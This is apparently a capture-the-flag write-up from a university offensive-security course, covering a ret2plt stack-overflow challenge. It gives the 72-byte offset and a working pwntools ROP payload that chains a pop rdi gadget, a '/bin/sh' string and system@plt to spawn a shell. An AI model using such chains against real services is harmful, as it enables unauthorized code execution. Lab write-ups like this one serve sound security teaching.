# Neon Dinner

**Category:** pwn / ret2plt (no ASLR bypass needed) · **Course:** Offensive Security (PoliTo)

## Challenge

The binary never calls `system()` directly in `vuln`, but it keeps `system` imported (resolvable via the PLT), and it bakes both a `"/bin/sh"` string and a `pop rdi; ret` gadget (the `pop_rdi_ret` function) into the binary itself.

## Vulnerability

Plain 64-byte stack buffer overflow via `read(..., 256)`, no canary. Because the binary resolves `system` through its own PLT/GOT and ships its own `/bin/sh` string and register-control gadget, a full ret2libc leak isn't even necessary — everything needed is already at fixed, non-randomised addresses (no PIE).

## Exploitation

1. Overflow offset to the saved return address: **72 bytes**.
2. Chain: `ret` (alignment) → `pop rdi; ret` → address of `"/bin/sh"` → `system@plt`.

As in `solve.py`:

```python
offset_ret = 72
ret_align  = 0x000000000040101a          # bare `ret`, for 16-byte stack alignment
pop_rdi    = elf.sym.pop_rdi_ret          # gadget compiled in as a function
binish     = next(elf.search(b'/bin/sh\x00'))

payload = flat(
    b'A' * offset_ret,
    p64(ret_align),
    p64(pop_rdi),
    p64(binish),
    p64(elf.plt.system),
)
```

## Files

- `main.c` — challenge source
- `ret2plt` — compiled challenge binary
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
